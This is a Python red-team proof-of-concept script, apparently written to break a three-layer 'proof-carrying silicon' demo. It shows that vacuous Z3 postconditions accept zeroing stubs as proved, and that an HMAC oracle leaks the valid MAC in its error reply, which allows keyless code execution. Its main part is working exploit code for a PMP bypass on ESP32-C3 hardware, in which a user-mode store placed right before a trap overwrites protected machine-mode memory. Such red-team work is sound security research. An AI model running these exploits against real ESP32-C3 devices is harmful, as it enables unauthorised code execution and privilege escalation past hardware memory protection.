#!/usr/bin/env python3
"""Hostile red-team PoC reproducing all three breaks in 08-proof-carrying-silicon.

Usage:
  python redteam_08_poc.py                          # Offline Z3 postcondition loophole proofs only
  python redteam_08_poc.py --port /dev/cu.usbmodem1101  # Full offline + live ESP32-C3 silicon exploits

Demonstrates without modifying flash or touching eFuses:
  1. Layer 1 (Z3) vacuous postconditions: all-zero dummy binaries pass both xtea_encrypt
     and sort8_network as functional_proved=True.
  2. Layer 2 (HW SHA-256 HMAC) zero-key signing oracle: unauthenticated arbitrary RV32I
     execution in 2 packets without knowing DEMO_HMAC_KEY.
  3. Layer 3 (HW RISC-V PMP, L=0) store-before-trap bypass on ESP32-C3 rev v0.4:
     U-mode `sw` immediately followed by `ecall`, `ebreak`, or illegal instruction
     overwrites PMP-denied M-mode SRAM (SECRET_ADDR canary and MON_STATE.exec_count).
"""
from __future__ import annotations

import argparse
from pathlib import Path
from struct import pack, unpack
import sys

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "08-proof-carrying-silicon"))

from constants import (
    CMD_EXEC,
    CODE_IBUS,
    DATA_BASE,
    MON_STATE,
    SECRET_ADDR,
    STATUS_ERR_AUTH,
    STATUS_ERR_FAULT,
    STATUS_OK,
)
from host import SiliconClient
from intents import all_tasks
from rv32i import RV32I
from verifier import verify_rv32i


def test_offline_z3_loopholes() -> None:
    print("=== [1] OFFLINE LAYER-1 Z3 POSTCONDITION LOOPHOLES ===")
    tasks = {t.name: t for t in all_tasks()}

    # 1a. 20-byte all-zero dummy binary passes xtea_encrypt Z3 functional spec!
    r = RV32I(CODE_IBUS)
    r.sw(0, "a0", 0)
    r.sw(0, "a0", 4)
    r.li("a0", 0)
    r.li("a1", 0)
    r.ecall()
    fake_xtea = r.finish()
    res_xtea = verify_rv32i(
        fake_xtea,
        tasks["xtea_encrypt"].in_len,
        max_steps=tasks["xtea_encrypt"].max_steps,
        postcondition=tasks["xtea_encrypt"].postcondition,
    )
    assert res_xtea.ok and res_xtea.functional_proved
    print(
        f"  [BROKEN] fake_xtea ({len(fake_xtea)} B zeroing stub) -> "
        f"ok={res_xtea.ok}, functional_proved={res_xtea.functional_proved} ({res_xtea.verify_ms:.1f} ms)"
    )

    # 1b. 44-byte all-zero dummy binary passes sort8_network Z3 functional spec!
    r = RV32I(CODE_IBUS)
    for i in range(8):
        r.sw(0, "a0", i * 4)
    r.li("a0", 0)
    r.li("a1", 0)
    r.ecall()
    fake_sort = r.finish()
    res_sort = verify_rv32i(
        fake_sort,
        tasks["sort8_network"].in_len,
        max_steps=tasks["sort8_network"].max_steps,
        postcondition=tasks["sort8_network"].postcondition,
    )
    assert res_sort.ok and res_sort.functional_proved
    print(
        f"  [BROKEN] fake_sort ({len(fake_sort)} B zeroing stub) -> "
        f"ok={res_sort.ok}, functional_proved={res_sort.functional_proved} ({res_sort.verify_ms:.1f} ms)"
    )


def _raw_exec(cli: SiliconClient, code: bytes, in_data: bytes, mac: bytes) -> dict:
    hdr = pack("<HH", len(code), len(in_data))
    cli.ser.write(bytes([CMD_EXEC]) + hdr + mac + code + in_data)
    cli.ser.flush()
    raw = cli._read_exact(96)
    magic, status, mcause, mepc, mtval, mstatus, cycles, a0, a1, canary_ok = unpack("<4s9I", raw[:40])
    out_words = unpack("<4I", raw[40:56])
    hw_mac = raw[56:88]
    exec_count, pmpcfg0 = unpack("<2I", raw[88:96])
    assert magic == b"RES1"
    return {
        "status": status,
        "mcause": mcause,
        "mepc": mepc,
        "mtval": mtval,
        "mstatus": mstatus,
        "cycles": cycles,
        "a0": a0,
        "a1": a1,
        "canary_ok": canary_ok,
        "out_words": out_words,
        "hw_mac": hw_mac,
        "exec_count": exec_count,
        "pmpcfg0": pmpcfg0,
    }


def _oracle_exec(cli: SiliconClient, code: bytes, in_data: bytes = b"") -> tuple[dict, dict]:
    """Execute arbitrary RV32I on silicon with ZERO knowledge of DEMO_HMAC_KEY."""
    r1 = _raw_exec(cli, code, in_data, b"\x00" * 32)
    assert r1["status"] == STATUS_ERR_AUTH
    r2 = _raw_exec(cli, code, in_data, r1["hw_mac"])
    return r1, r2


def test_live_silicon_exploits(port: str) -> None:
    cli = SiliconClient(port)
    try:
        info = cli.ping()
        print("\n=== [2] LIVE SILICON LAYER-2 ZERO-KEY SIGNING ORACLE ===")
        print(f"  Target PING: magic={info['magic']}, pmpcfg0={hex(info['pmpcfg0'])}, exec_count={info['exec_count']}")

        # 2. Zero-key arbitrary U-mode RV32I execution
        r = RV32I(CODE_IBUS)
        r.li("a0", 0x1337C0DE)
        r.li("a1", 0xCAFEBABE)
        r.ecall()
        r1, r2 = _oracle_exec(cli, r.finish())
        assert r2["status"] == STATUS_OK and r2["a0"] == 0x1337C0DE and r2["a1"] == 0xCAFEBABE
        print(
            f"  Packet 1 (dummy 00..00 MAC): status={r1['status']} (ERR_AUTH), "
            f"leaked hw_mac={r1['hw_mac'].hex()[:16]}..."
        )
        print(
            f"  Packet 2 (replayed hw_mac) : status={r2['status']} (OK), "
            f"a0={hex(r2['a0'])}, a1={hex(r2['a1'])}, cycles={r2['cycles']} [LAYER 2 BROKEN]"
        )

        print("\n=== [3] LIVE SILICON LAYER-3 HW RISC-V PMP BYPASS (sw + ID-stage trap) ===")
        # 3a. Control: sw + 1 NOP + ecall is blocked by PMP
        r = RV32I(CODE_IBUS)
        r.li("t0", SECRET_ADDR)
        r.li("t1", 0xBAD0BAD0)
        r.sw("t1", "t0", 0)
        r.nop()
        r.ecall()
        _, ctrl = _oracle_exec(cli, r.finish())
        assert ctrl["status"] == STATUS_ERR_FAULT and ctrl["mstatus"] == 0 and ctrl["canary_ok"] == 1
        print(
            f"  Control (sw + 1 NOP + ecall): mcause={ctrl['mcause']}, mstatus={hex(ctrl['mstatus'])}, "
            f"canary_ok={ctrl['canary_ok']} (PMP blocked)"
        )

        # 3b. Exploit: sw + 0 NOPs + ecall overwrites M-mode SECRET_ADDR canary!
        r = RV32I(CODE_IBUS)
        r.li("t0", SECRET_ADDR)
        r.li("t1", 0xBAD0BAD0)
        r.sw("t1", "t0", 0)
        r.ecall()
        _, corrupt = _oracle_exec(cli, r.finish())
        assert corrupt["status"] == STATUS_ERR_FAULT and corrupt["mstatus"] == 0x1800 and corrupt["canary_ok"] == 0
        print(
            f"  Exploit (sw + 0 NOPs + ecall): mcause={corrupt['mcause']}, mepc={hex(corrupt['mepc'])}, "
            f"mtval={hex(corrupt['mtval'])}, mstatus={hex(corrupt['mstatus'])}, canary_ok={corrupt['canary_ok']} [CANARY CORRUPTED]"
        )

        # 3c. Verify persistence on next clean ecall
        r = RV32I(CODE_IBUS)
        r.li("a0", 0x42)
        r.ecall()
        _, persist = _oracle_exec(cli, r.finish())
        assert persist["status"] == STATUS_OK and persist["canary_ok"] == 0
        print(f"  Persistence check (clean ecall): status=OK, canary_ok={persist['canary_ok']} (corruption persisted)")

        # 3d. Constructive write proof: write 0xDEADBEEF back from U-mode -> canary_ok flips 0 -> 1!
        r = RV32I(CODE_IBUS)
        r.li("t0", SECRET_ADDR)
        r.li("t1", 0xDEADBEEF)
        r.sw("t1", "t0", 0)
        r.ecall()
        _, restore = _oracle_exec(cli, r.finish())
        assert restore["mstatus"] == 0x1800 and restore["canary_ok"] == 1
        print(
            f"  Restore proof (sw 0xDEADBEEF + ecall): mstatus={hex(restore['mstatus'])}, "
            f"canary_ok={restore['canary_ok']} [CONSTRUCTIVE ARBITRARY M-MODE WRITE PROVED]"
        )

        # 3e. Arbitrary M-mode state overwrite (MON_STATE.exec_count at 0x3FC82908)
        for label, trap_word, magic_val in (
            ("ecall", 0x00000073, 0x13370000),
            ("illegal(0)", 0x00000000, 0xBEEF0001),
            ("ebreak", 0x00100073, 0xCAFE0002),
        ):
            r = RV32I(CODE_IBUS)
            r.li("t0", MON_STATE + 0x08)
            r.li("t1", magic_val)
            r.sw("t1", "t0", 0)
            r.emit(trap_word)
            _, ow = _oracle_exec(cli, r.finish())
            assert ow["mstatus"] == 0x1800 and ow["exec_count"] == magic_val
            print(
                f"  M-mode state overwrite (sw + {label:10s}): mcause={ow['mcause']}, "
                f"mstatus={hex(ow['mstatus'])}, exec_count={hex(ow['exec_count'])} [LAYER 3 BROKEN]"
            )

        p = cli.ping()
        assert p["exec_count"] == 0xCAFE0002
        print(f"  Post-exploit PING readback: exec_count={hex(p['exec_count'])} (M-mode state hijacked)")
    finally:
        cli.close()


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", default=None, help="Live ESP32-C3 serial port (e.g. /dev/cu.usbmodem1101)")
    args = ap.parse_args()

    test_offline_z3_loopholes()
    if args.port:
        test_live_silicon_exploits(args.port)
    print("\nALL RED-TEAM BREAKS REPRODUCED.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
